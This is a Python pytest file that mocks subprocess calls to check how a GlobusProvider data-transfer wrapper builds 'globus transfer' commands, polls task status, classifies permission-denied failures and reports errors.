"""
L14 cheat-guards — GlobusProvider wire-protocol shape.

GlobusProvider shells out to `globus transfer` + `globus task show`
and parses --format json output. The whole thing is mediated by
subprocess; we mock it carefully to pin:

  - Submit shape: argv is exactly the canonical
    `globus transfer <local>:<src> <remote>:<dst> --label ...
     --encrypt-data --format json` (no shell, no env-leakage).
  - Sync wait blocks until SUCCEEDED, surfaces FAILED with
    fatal_error.code/description.
  - INACTIVE status (creds expired) hard-errors immediately rather
    than spinning forever.
  - `globus` CLI not on PATH surfaces a clear actionable error
    rather than a stack trace.
  - Endpoint UUIDs from the validated config thread into argv
    correctly (local→remote for upload, remote→local for download).
  - globus_task_status (the public poll primitive) refuses smuggled
    metacharacters in task_id BEFORE any subprocess, and reports the
    TASK's real state — a FAILED task must never read as success.
"""
from __future__ import annotations

import subprocess
from pathlib import Path
from unittest.mock import MagicMock

import pytest

from agent.skills import transfer_providers


_LOCAL_EP = "11111111-1111-1111-1111-111111111111"
_REMOTE_EP = "22222222-2222-2222-2222-222222222222"
_TASK_ID = "33333333-3333-3333-3333-333333333333"


def _globus_block() -> dict:
    return {
        "local_endpoint_id":    _LOCAL_EP,
        "local_endpoint_name":  "my-laptop",
        "remote_endpoint_id":   _REMOTE_EP,
        "remote_endpoint_name": "HPC DataMover",
    }


def _env_ssh() -> dict:
    return {"name": "hpc", "type": "ssh",
            "host": "hpc.example.edu", "user": "user1"}


def _provider() -> transfer_providers.GlobusProvider:
    return transfer_providers.GlobusProvider(_globus_block())


# ===========================================================================
# Argv shape — the most security-relevant pin
# ===========================================================================

def _fake_run_submit_then_succeeded(captured):
    """Drive the REAL sync path: answer `globus transfer` with a task_id, then
    answer the first `globus task show` poll with SUCCEEDED so the loop exits
    on iteration one. (This used to pass async_return=True to skip the poll —
    that flag is gone, and skipping the poll was never the point: these tests
    exist to pin the argv shape of the LIVE sync transfer.)"""
    def fake_run(argv, *a, **kw):
        captured.append(argv)
        mock = MagicMock()
        mock.returncode = 0
        mock.stderr = ""
        if "transfer" in argv[:2]:
            mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
        else:                                   # `globus task show <id>`
            mock.stdout = ('{"status": "SUCCEEDED", "bytes_transferred": 2, '
                           '"files_transferred": 1, "nice_status": null}')
        return mock
    return fake_run


class TestThisMachinesEndpoint:
    """Globus accepts a task for an endpoint that is not connected and lets it wait, so
    the endpoint on this machine is asked before anything is submitted."""

    def _transfer(self, tmp_path, direction):
        f = tmp_path / "x.txt"
        f.write_text("hi")
        if direction == "upload":
            return _provider().upload_one(env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
                                          local_sha256="0" * 64, timeout=60)
        return _provider().download_one(env=_env_ssh(), abs_remote_path="/work/u/in.bam",
                                        local_path=tmp_path / "in.bam", timeout=60)

    @pytest.mark.integration
    @pytest.mark.parametrize("direction", ["upload", "download"])
    @pytest.mark.parametrize("answer, word", [
        ('{"gcp_connected": false, "gcp_paused": false}', "is not connected"),
        ('{"gcp_connected": true, "gcp_paused": true}', "is paused"),
    ])
    def test_nothing_is_submitted_while_it_is_down(self, monkeypatch, tmp_path, direction, answer, word):
        ran = []

        def fake_run(argv, *a, **kw):
            ran.append(argv)
            return MagicMock(returncode=0, stderr="", stdout=answer)
        monkeypatch.setattr(subprocess, "run", fake_run)
        out = self._transfer(tmp_path, direction)
        assert (out["outcome"], out["code"]) == ("broke", "transfer.globus_local_endpoint_down"), out
        assert f"Globus Connect Personal on this machine (endpoint 'my-laptop') {word}" in out["error"]
        assert out["error"].endswith("then retry. Nothing was submitted.")
        assert ran == [["globus", "endpoint", "show", _LOCAL_EP, "--format", "json"]]

    @pytest.mark.integration
    @pytest.mark.parametrize("returncode, answer", [
        (0, '{"gcp_connected": true, "gcp_paused": false}'),
        (0, '{"gcp_connected": null, "gcp_paused": null}'),
        (0, "not json"),
        (0, "[]"),
        (1, '{"gcp_connected": false}'),
    ], ids=["connected", "another kind of endpoint", "not json", "not an object", "the command failed"])
    def test_any_other_answer_lets_the_transfer_go(self, monkeypatch, tmp_path, returncode, answer):
        captured = []
        rest = _fake_run_submit_then_succeeded(captured)

        def fake_run(argv, *a, **kw):
            if argv[1] != "endpoint":
                return rest(argv, *a, **kw)
            captured.append(argv)
            return MagicMock(returncode=returncode, stderr="", stdout=answer)
        monkeypatch.setattr(subprocess, "run", fake_run)
        out = self._transfer(tmp_path, "upload")
        assert "error" not in out, out
        assert [c[1] for c in captured] == ["endpoint", "transfer", "task", "rename"]


class TestSubmitArgvShape:
    @pytest.mark.integration
    def test_upload_argv_is_local_to_remote(self, monkeypatch, tmp_path):
        captured = []
        monkeypatch.setattr(subprocess, "run", _fake_run_submit_then_succeeded(captured))
        f = tmp_path / "x.txt"
        f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" not in out, out
        assert captured[0][:3] == ["globus", "endpoint", "show"], "this machine's endpoint is asked first"
        argv = captured[1]
        # argv[0] is `globus`, argv[1] is `transfer`
        assert argv[0] == "globus"
        assert argv[1] == "transfer"
        # Source is the LOCAL endpoint, destination is REMOTE — under the
        # partial name, renamed into place once the task SUCCEEDED.
        assert argv[2] == f"{_LOCAL_EP}:{f}"
        assert argv[3] == f"{_REMOTE_EP}:/work/u/.x.txt.partial"
        assert captured[-1] == ["globus", "rename", _REMOTE_EP,
                                "/work/u/.x.txt.partial", "/work/u/x.txt"]
        # Encrypted by default + JSON output for parsing.
        assert "--encrypt-data" in argv
        assert "--format" in argv
        fmt_idx = argv.index("--format")
        assert argv[fmt_idx + 1] == "json"
        assert "--label" in argv

    @pytest.mark.integration
    def test_download_argv_is_remote_to_local(self, monkeypatch, tmp_path):
        captured = []
        fake = _fake_run_submit_then_succeeded(captured)

        def landing(argv, *a, **kw):
            if "transfer" in argv[:2]:   # SUCCEEDED → the sync path sha256s what arrived
                Path(argv[3].split(":", 1)[1]).write_bytes(b"landed")
            return fake(argv, *a, **kw)
        monkeypatch.setattr(subprocess, "run", landing)
        out_path = tmp_path / "fetched.bam"
        out = _provider().download_one(
            env=_env_ssh(), abs_remote_path="/work/u/in.bam",
            local_path=out_path, timeout=60)
        assert "error" not in out, out
        argv = captured[1]                      # after the look at this machine's endpoint
        # Source is REMOTE, destination is LOCAL — under the partial name, put in
        # place once the task SUCCEEDED and what landed was read.
        assert argv[2] == f"{_REMOTE_EP}:/work/u/in.bam"
        assert argv[3] == f"{_LOCAL_EP}:{tmp_path / '.fetched.bam.partial'}"
        assert out_path.read_bytes() == b"landed"
        assert not (tmp_path / ".fetched.bam.partial").exists()


# ===========================================================================
# Sync wait behavior
# ===========================================================================

class TestSyncWait:
    @pytest.mark.integration
    def test_sync_blocks_until_succeeded(self, monkeypatch, tmp_path):
        # Submit returns immediately; task_show returns ACTIVE twice then
        # SUCCEEDED. The provider must poll past the ACTIVEs.
        task_states = iter([
            {"DATA_TYPE": "task", "task_id": _TASK_ID, "status": "ACTIVE"},
            {"DATA_TYPE": "task", "task_id": _TASK_ID, "status": "ACTIVE"},
            {"DATA_TYPE": "task", "task_id": _TASK_ID, "status": "SUCCEEDED",
             "bytes_transferred": 1234, "files_transferred": 1,
             "nice_status": None, "fatal_error": None},
        ])
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            elif argv[1] == "rename":
                mock.stdout = ""
            else:
                mock.stdout = _json.dumps(next(task_states))
            return mock
        # Patch sleep so we don't pay real time waiting.
        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert out["success"] is True
        assert out["task_id"] == _TASK_ID
        assert out["verified_method"] == "globus_end_to_end"
        assert out["bytes"] == 1234

    @pytest.mark.integration
    def test_failed_task_returns_clear_error(self, monkeypatch, tmp_path):
        # Generic FAILED — anything OTHER than the PERMISSION_DENIED
        # data_access case (covered separately) should surface as a
        # clear error with the fatal_error code + description.
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            else:
                mock.stdout = _json.dumps({
                    "DATA_TYPE": "task", "task_id": _TASK_ID,
                    "status": "FAILED",
                    "fatal_error": {"code": "ENDPOINT_ERROR",
                                    "description": "remote path readonly"},
                })
            return mock
        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/ro/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" in out
        assert "FAILED" in out["error"]
        assert "ENDPOINT_ERROR" in out["error"]
        assert "remote path readonly" in out["error"]
        assert out["task_id"] == _TASK_ID

    @pytest.mark.integration
    def test_inactive_short_circuits(self, monkeypatch, tmp_path):
        # INACTIVE = creds expired. We DON'T spin on it; we surface
        # immediately with a hint pointing at `globus session update`.
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            else:
                mock.stdout = _json.dumps({
                    "DATA_TYPE": "task", "task_id": _TASK_ID,
                    "status": "INACTIVE",
                    "nice_status": "Creds Expired",
                })
            return mock
        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" in out
        assert "INACTIVE" in out["error"]
        assert "Creds Expired" in out["error"]
        assert out.get("hint")


    @staticmethod
    def _globus(shows, calls):
        """A CLI that takes the submit, then answers each `task show` with the next of
        `shows`: a dict is the task as Globus gives it, a string the stderr of a call
        that failed. Every other command succeeds and says nothing."""
        import json as _json
        left = iter(shows)

        def fake_run(argv, *a, **kw):
            calls.append(argv[1:3])
            mock = MagicMock(returncode=0, stderr="", stdout="")
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            elif argv[1:3] == ["task", "show"]:
                answer = next(left)
                if isinstance(answer, str):
                    mock.returncode, mock.stderr = 1, answer
                else:
                    mock.stdout = _json.dumps(answer)
            return mock
        return fake_run

    def _upload(self, monkeypatch, tmp_path, shows):
        import time
        calls: list = []
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", self._globus(shows, calls))
        f = tmp_path / "x.txt"
        f.write_text("hi")
        out = _provider().upload_one(env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
                                     local_sha256="0" * 64, timeout=60)
        return out, calls

    _DONE = {"status": "SUCCEEDED", "bytes_transferred": 2, "files_transferred": 1, "nice_status": None}
    _MISSING = {"status": "ACTIVE", "nice_status": "FILE_NOT_FOUND"}

    @pytest.mark.integration
    def test_a_poll_that_goes_unanswered_is_asked_again(self, monkeypatch, tmp_path):
        """One dropped connection is not the end of a wait: the task is Globus's, and
        the next poll says where it stands."""
        out, calls = self._upload(monkeypatch, tmp_path, [
            "Connection reset", "Connection reset", {"status": "ACTIVE"}, "Connection reset",
            "Connection reset", self._DONE])
        assert out.get("success") is True, out
        assert calls.count(["task", "show"]) == 6 and ["task", "cancel"] not in calls

    @pytest.mark.integration
    def test_three_polls_in_a_row_unanswered_end_the_wait_and_leave_the_task_to_be_asked_about(
            self, monkeypatch, tmp_path):
        out, calls = self._upload(monkeypatch, tmp_path, ["Connection reset"] * 3)
        assert (out["outcome"], out["code"]) == ("loop", "transfer.globus_task_unobserved"), out
        assert out["task_id"] == _TASK_ID and "Connection reset" in out["error"]
        assert calls.count(["task", "show"]) == 3 and ["task", "cancel"] not in calls

    @pytest.mark.integration
    def test_a_cli_that_is_gone_is_not_asked_again(self, monkeypatch, tmp_path):
        import time
        shows: list = []

        def fake_run(argv, *a, **kw):
            if argv[1] == "transfer":
                return MagicMock(returncode=0, stderr="", stdout=f'{{"task_id": "{_TASK_ID}"}}')
            if argv[1:3] == ["task", "show"]:
                shows.append(argv)
                raise FileNotFoundError("globus")
            return MagicMock(returncode=0, stderr="", stdout="")
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)
        f = tmp_path / "x.txt"
        f.write_text("hi")
        out = _provider().upload_one(env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
                                     local_sha256="0" * 64, timeout=60)
        assert out["code"] == "transfer.globus_task_unobserved" and len(shows) == 1, out

    @pytest.mark.integration
    def test_a_file_globus_cannot_find_ends_the_wait_and_the_task(self, monkeypatch, tmp_path):
        """Globus tries a file that is not there again and again, for a day. Twelve
        polls saying so (two minutes) end it: the task is cancelled, so it holds nothing,
        and the answer names the source."""
        import time
        calls: list = []
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", self._globus([self._MISSING] * 20, calls))
        local = tmp_path / "in.bam"
        out = _provider().download_one(env=_env_ssh(), abs_remote_path="/work/u/in.bam", local_path=local,
                                       timeout=60)
        assert (out["outcome"], out["code"]) == ("broke", "transfer.globus_source_missing"), out
        assert "reported FILE_NOT_FOUND on 12 polls in a row: /work/u/in.bam, or a file under it, is not there" \
            in out["error"]
        assert out["error"].endswith("The task was cancelled, so a retry cannot race it.")
        assert calls.count(["task", "show"]) == 12 and calls[-1] == ["task", "cancel"]
        assert not local.exists() and not (tmp_path / ".in.bam.partial").exists()

    @pytest.mark.integration
    def test_a_file_found_on_a_later_look_is_not_given_up(self, monkeypatch, tmp_path):
        """A file another node wrote a moment ago can read as missing where the endpoint
        looks; Globus's own next try finds it. The count starts again from there."""
        out, calls = self._upload(monkeypatch, tmp_path, (
            [self._MISSING] * 11 + [{"status": "ACTIVE", "nice_status": "OK"}] + [self._MISSING] * 11 + [self._DONE]))
        assert out.get("success") is True, out
        assert calls.count(["task", "show"]) == 24 and ["task", "cancel"] not in calls


# ===========================================================================
# data_access consent gap — the most common first-time-setup failure
# ===========================================================================

class TestPermissionDeniedClassifier:
    """PERMISSION_DENIED has three real root causes: a local GCP path
    restriction, a missing data_access consent on the remote, and
    remote-side POSIX permissions. They present identically at the task
    level (status=ACTIVE, nice_status=PERMISSION_DENIED); the classifier
    fetches the task's event list and routes the hint by which endpoint
    reported the error."""

    @staticmethod
    def _local_path_block_event() -> dict:
        # The shape Globus emits when GCP refuses to scan a path that
        # isn't in its Accessible Folders list.
        import json as _json
        return {
            "DATA": [{
                "DATA_TYPE": "event",
                "code": "PERMISSION_DENIED",
                "description": "permission denied",
                "is_error": True,
                "details": _json.dumps({
                    "context": [{
                        "operation": "Directory List / File Scan",
                        "path": "/tmp/probe.txt",
                    }],
                    "error": {
                        "body": "500 Command failed : Path not allowed.\n",
                        "code": 500,
                        "endpoint": f"my data ({_LOCAL_EP})",
                        "server": "Globus Connect",
                        "type": "FTPServerError",
                    },
                }),
            }],
        }

    @staticmethod
    def _remote_consent_event() -> dict:
        import json as _json
        return {
            "DATA": [{
                "DATA_TYPE": "event",
                "code": "PERMISSION_DENIED",
                "description": "permission denied",
                "is_error": True,
                "details": _json.dumps({
                    "context": [{
                        "operation": "FTP STOR",
                        "path": "/work/u/dest.bam",
                    }],
                    "error": {
                        "body": ("Missing data_access consent on the "
                                 "destination GCS endpoint."),
                        "code": 530,
                        "endpoint": f"HPC DataMover ({_REMOTE_EP})",
                        "type": "GCSError",
                    },
                }),
            }],
        }

    @staticmethod
    def _remote_fs_event() -> dict:
        import json as _json
        return {
            "DATA": [{
                "DATA_TYPE": "event",
                "code": "PERMISSION_DENIED",
                "description": "permission denied",
                "is_error": True,
                "details": _json.dumps({
                    "context": [{
                        "operation": "FTP STOR",
                        "path": "/work/readonly/dest.bam",
                    }],
                    "error": {
                        "body": ("Permission denied: cannot write to "
                                 "/work/readonly (POSIX EACCES)."),
                        "code": 550,
                        "endpoint": f"HPC DataMover ({_REMOTE_EP})",
                        "type": "FTPServerError",
                    },
                }),
            }],
        }

    @pytest.mark.integration
    def test_local_path_not_allowed(self, monkeypatch, tmp_path):
        # GCP refuses to scan the source path → classifier surfaces the
        # "add to Accessible Folders" hint, NOT a consent hint.
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            elif argv[1] == "task" and argv[2] == "show":
                mock.stdout = _json.dumps({
                    "DATA_TYPE": "task", "task_id": _TASK_ID,
                    "status": "ACTIVE", "nice_status": "PERMISSION_DENIED",
                })
            elif argv[1] == "task" and argv[2] == "event-list":
                mock.stdout = _json.dumps(
                    TestPermissionDeniedClassifier._local_path_block_event())
            return mock
        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" in out
        assert out["classification"] == "local_path_not_allowed"
        assert "/tmp/probe.txt" in out["error"]
        assert "Accessible Folders" in out["error"]
        # MUST NOT recommend the consent fix — it'd mislead.
        assert "globus login --gcs" not in out["error"]
        assert out["hint"] == "GCP Accessible Folders restriction on local source"

    @pytest.mark.integration
    def test_event_written_late_is_still_classified(self, monkeypatch,
                                                    tmp_path):
        # THE RACE. Globus flips the TASK to PERMISSION_DENIED before it
        # writes the error EVENT. We detect the status and classify at once,
        # so the first event-list read can come back empty — and empty is
        # indistinguishable from undecodable.
        #
        # Measured on a real cluster: a download whose local destination sat
        # outside GCP's Access list — the commonest setup mistake, and one
        # this classifier already has a bucket for — degraded to `unknown`
        # purely because it asked too early. The bucket and the hint both
        # existed; the user got the generic fallback anyway.
        import json as _json
        calls = {"event_list": 0}

        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            elif argv[1] == "task" and argv[2] == "show":
                mock.stdout = _json.dumps({
                    "DATA_TYPE": "task", "task_id": _TASK_ID,
                    "status": "ACTIVE", "nice_status": "PERMISSION_DENIED",
                })
            elif argv[1] == "task" and argv[2] == "event-list":
                calls["event_list"] += 1
                # Empty history on the first read; the real event lands next.
                if calls["event_list"] == 1:
                    mock.stdout = _json.dumps({"DATA": []})
                else:
                    mock.stdout = _json.dumps(
                        TestPermissionDeniedClassifier
                        ._local_path_block_event())
            return mock

        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert calls["event_list"] >= 2, "classifier gave up after one read"
        assert out["classification"] == "local_path_not_allowed"
        assert "Accessible Folders" in out["error"]

    @pytest.mark.integration
    def test_persistently_empty_history_stays_unknown(self, monkeypatch,
                                                      tmp_path):
        # The retry must not invent a verdict. A history that never carries a
        # decodable error stays `unknown` — bounded, and honest about why.
        import json as _json

        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            elif argv[1] == "task" and argv[2] == "show":
                mock.stdout = _json.dumps({
                    "DATA_TYPE": "task", "task_id": _TASK_ID,
                    "status": "ACTIVE", "nice_status": "PERMISSION_DENIED",
                })
            elif argv[1] == "task" and argv[2] == "event-list":
                mock.stdout = _json.dumps({"DATA": []})
            return mock

        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert out["classification"] == "unknown"
        assert "attempt(s)" in out["error"]

    @pytest.mark.integration
    def test_remote_consent_missing(self, monkeypatch, tmp_path):
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            elif argv[1] == "task" and argv[2] == "show":
                mock.stdout = _json.dumps({
                    "DATA_TYPE": "task", "task_id": _TASK_ID,
                    "status": "ACTIVE", "nice_status": "PERMISSION_DENIED",
                })
            elif argv[1] == "task" and argv[2] == "event-list":
                mock.stdout = _json.dumps(
                    TestPermissionDeniedClassifier._remote_consent_event())
            return mock
        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" in out
        assert out["classification"] == "remote_consent_missing"
        assert "globus login --gcs" in out["error"]
        assert _REMOTE_EP in out["error"]
        # MUST NOT mention GCP Accessible Folders — that's the wrong fix.
        assert "Accessible Folders" not in out["error"]
        assert out["hint"] == "missing data_access consent on remote GCS"

    @pytest.mark.integration
    def test_remote_filesystem(self, monkeypatch, tmp_path):
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            elif argv[1] == "task" and argv[2] == "show":
                mock.stdout = _json.dumps({
                    "DATA_TYPE": "task", "task_id": _TASK_ID,
                    "status": "ACTIVE", "nice_status": "PERMISSION_DENIED",
                })
            elif argv[1] == "task" and argv[2] == "event-list":
                mock.stdout = _json.dumps(
                    TestPermissionDeniedClassifier._remote_fs_event())
            return mock
        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" in out
        assert out["classification"] == "remote_filesystem"
        assert "/work/readonly/dest.bam" in out["error"]
        assert "POSIX EACCES" in out["error"]
        # Don't suggest a Globus consent fix — that's not what's wrong.
        assert "globus login --gcs" not in out["error"]
        assert out["hint"] == "remote filesystem permission denied"

    @pytest.mark.integration
    def test_event_list_fetch_failure_falls_back_to_honest_unknown(
            self, monkeypatch, tmp_path):
        # If event-list itself errors (Globus API hiccup, CLI uninstalled
        # mid-task), we MUST NOT lie about the cause — surface "unknown"
        # with an honest pointer to the manual command.
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.stderr = ""
            if argv[1] == "transfer":
                mock.returncode = 0
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            elif argv[1] == "task" and argv[2] == "show":
                mock.returncode = 0
                mock.stdout = _json.dumps({
                    "DATA_TYPE": "task", "task_id": _TASK_ID,
                    "status": "ACTIVE", "nice_status": "PERMISSION_DENIED",
                })
            elif argv[1] == "task" and argv[2] == "event-list":
                mock.returncode = 1
                mock.stderr = "API temporarily unavailable"
                mock.stdout = ""
            return mock
        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" in out
        assert out["classification"] == "unknown"
        assert "event-list" in out["error"]
        assert f"globus task event-list {_TASK_ID}" in out["error"]
        # Don't invent a fix we can't justify.
        assert "globus login --gcs" not in out["error"]

    @pytest.mark.integration
    def test_active_without_permission_denied_keeps_polling(
            self, monkeypatch, tmp_path):
        # Benign nice_status values must NOT trip the classifier.
        import json as _json
        states = iter([
            {"DATA_TYPE": "task", "task_id": _TASK_ID, "status": "ACTIVE",
             "nice_status": "OK"},
            {"DATA_TYPE": "task", "task_id": _TASK_ID, "status": "ACTIVE",
             "nice_status": "Queued"},
            {"DATA_TYPE": "task", "task_id": _TASK_ID, "status": "SUCCEEDED",
             "bytes_transferred": 42, "files_transferred": 1,
             "nice_status": None, "fatal_error": None},
        ])
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            if argv[1] == "transfer":
                mock.stdout = f'{{"task_id": "{_TASK_ID}"}}'
            elif argv[1] == "rename":
                mock.stdout = ""
            else:
                mock.stdout = _json.dumps(next(states))
            return mock
        import time
        monkeypatch.setattr(time, "sleep", lambda *a, **kw: None)
        monkeypatch.setattr(subprocess, "run", fake_run)

        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert out["success"] is True
        assert out["verified_method"] == "globus_end_to_end"


# ===========================================================================
# No-overwrite check + parent-dir prep — Globus is ssh-FREE
# ===========================================================================

class TestGlobusPreflightIsSshFree:
    """The whole point of the clean fix: a Globus transfer makes ZERO
    ssh calls. The no-overwrite check goes through `globus stat`, and the
    parent-dir prep is a no-op (Globus auto-creates the tree). These
    tests pin that the provider never shells `ssh` and that the `globus
    stat` existence logic is correct."""

    @pytest.mark.integration
    def test_remote_exists_true_when_stat_finds_the_path(self, monkeypatch):
        import json as _json
        captured = []
        def fake_run(argv, *a, **kw):
            captured.append(argv)
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            mock.stdout = _json.dumps({"name": "hifiasm.tar", "type": "file",
                                       "size": 10})
            return mock
        monkeypatch.setattr(subprocess, "run", fake_run)
        out = _provider().remote_exists(
            env=_env_ssh(),
            abs_remote_path="/work/u/CONTAINERS/hifiasm.tar", timeout=30)
        assert out == {"exists": True}
        # It used `globus stat` on the path itself, never ssh.
        assert captured[0][:3] == ["globus", "stat",
                                   f"{_REMOTE_EP}:/work/u/CONTAINERS/hifiasm.tar"]
        assert all(a != "ssh" for call in captured for a in call)

    @pytest.mark.integration
    def test_a_hidden_name_is_seen(self, monkeypatch):
        # A listing without --all leaves dot-files out; stat asks about the
        # path itself, so an existing `.name` is never overwritten.
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            mock.stdout = _json.dumps({"name": ".hidden", "type": "file"})
            return mock
        monkeypatch.setattr(subprocess, "run", fake_run)
        out = _provider().remote_exists(
            env=_env_ssh(), abs_remote_path="/work/u/.hidden", timeout=30)
        assert out == {"exists": True}

    @pytest.mark.integration
    def test_remote_exists_false_only_on_not_found(self, monkeypatch):
        # `globus stat` prints the API's NotFound body (exit 0) only when
        # nothing is at the path — the one answer that means "absent".
        import json as _json
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 0; mock.stderr = ""
            mock.stdout = _json.dumps({"code": "NotFound",
                                       "message": "Path not found"})
            return mock
        monkeypatch.setattr(subprocess, "run", fake_run)
        out = _provider().remote_exists(
            env=_env_ssh(),
            abs_remote_path="/work/u/NEW_DIR/hifiasm.tar", timeout=30)
        assert out == {"exists": False}

    @pytest.mark.integration
    def test_remote_exists_surfaces_real_error_not_absent(self, monkeypatch):
        # A non-NotFound failure (consent/auth/perms) must NOT be
        # silently treated as "absent / safe to write" — it surfaces as
        # an error so the no-overwrite contract isn't bypassed by a
        # transient ls failure.
        def fake_run(argv, *a, **kw):
            mock = MagicMock(); mock.returncode = 1
            mock.stdout = ""
            mock.stderr = ("GlobusAPIError: PermissionDenied: consent "
                           "required for data_access")
            return mock
        monkeypatch.setattr(subprocess, "run", fake_run)
        out = _provider().remote_exists(
            env=_env_ssh(),
            abs_remote_path="/work/u/CONTAINERS/hifiasm.tar", timeout=30)
        assert "error" in out
        assert "exists" not in out

    @pytest.mark.integration
    def test_ensure_parent_dir_is_noop_no_subprocess(self, monkeypatch):
        # Globus auto-creates the destination tree — ensure_parent_dir
        # must do NOTHING (and crucially, never ssh).
        called = []
        monkeypatch.setattr(subprocess, "run",
                            lambda *a, **kw: called.append(a) or MagicMock())
        out = _provider().ensure_parent_dir(
            env=_env_ssh(),
            abs_remote_path="/work/u/CONTAINERS/hifiasm.tar", timeout=30)
        assert out is None
        assert called == []


# ===========================================================================
# Async return — no polling, immediate task_id
# ===========================================================================

# ===========================================================================
# CLI-missing / auth / consent — actionable hints
# ===========================================================================

class TestCliMissing:
    @pytest.mark.integration
    def test_globus_cli_not_on_path(self, monkeypatch, tmp_path):
        def fake_run(*a, **kw):
            raise FileNotFoundError("globus")
        monkeypatch.setattr(subprocess, "run", fake_run)
        f = tmp_path / "x.txt"; f.write_text("hi")
        out = _provider().upload_one(
            env=_env_ssh(), local_path=f, abs_remote_path="/work/u/x.txt",
            local_sha256="0"*64, timeout=60)
        assert "error" in out
        assert "not on PATH" in out["error"]
